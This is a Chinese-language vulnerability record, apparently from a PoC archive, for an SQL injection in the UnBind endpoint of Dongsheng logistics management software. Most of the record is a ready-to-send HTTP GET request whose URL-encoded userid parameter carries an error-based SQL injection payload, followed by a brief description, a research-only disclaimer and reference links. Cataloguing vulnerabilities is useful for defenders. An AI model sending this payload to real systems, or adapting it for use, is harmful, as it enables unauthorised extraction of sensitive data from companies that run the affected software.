---
title: 东胜物流软件 UnBind 存在SQL注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: 东胜
product: 东胜物流管理软件
published: '2025-11-05'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10312.html
biupoc_url: https://poc.biu.life/ti/WzO_8X5fV_ToyyOobWJWZ5GYEA4Fjhn5kpl_VqSAF95bttZ43sPMyJoQSEJdxilafCXHh0XjsSR8pC310z5lGv3nuNCDzv8E9gE
references:
- https://www.ddpoc.com/DVB-2025-10312.html
- https://cn-sec.com/archives/4661973.html
- https://cn-sec.com/archives/4694159.html
- https://www.wlaqsys.com/archives/12175
- https://cn-sec.com/archives/4678862.html
- https://buaq.net/go-375287.html
- https://www.wlaqsys.com/archives/12189
---

# 东胜物流软件 UnBind 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WzO_8X5fV_ToyyOobWJWZ5GYEA4Fjhn5kpl_VqSAF95bttZ43sPMyJoQSEJdxilafCXHh0XjsSR8pC310z5lGv3nuNCDzv8E9gE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-11-05
- **PoC 状态**：Public

## 描述

东胜物流软件 UnBind 存在SQL注入漏洞，攻击者可获取数据库敏感数据，造成信息泄露

## PoC

```http
GET
/Mobile/Login/UnBind?userid=-2963%27+OR+1636+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%28120%29%2BCHAR%28113%29%
2BCHAR%2898%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%281636%3D1636%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%
29+END%29%29%2BCHAR%28113%29%2BCHAR%28113%29%2BCHAR%28113%29%2BCHAR%2898%29%2BCHAR%28113%29%29%29--+oTEn
HTTP/1.1
```

独立文件：[`pocs/2025/2025_东胜物流软件-unbind-存在sql注入漏洞.http`](../../pocs/2025/2025_东胜物流软件-unbind-存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10312.html
- https://cn-sec.com/archives/4661973.html
- https://cn-sec.com/archives/4694159.html
- https://www.wlaqsys.com/archives/12175
- https://cn-sec.com/archives/4678862.html
- https://buaq.net/go-375287.html
- https://www.wlaqsys.com/archives/12189
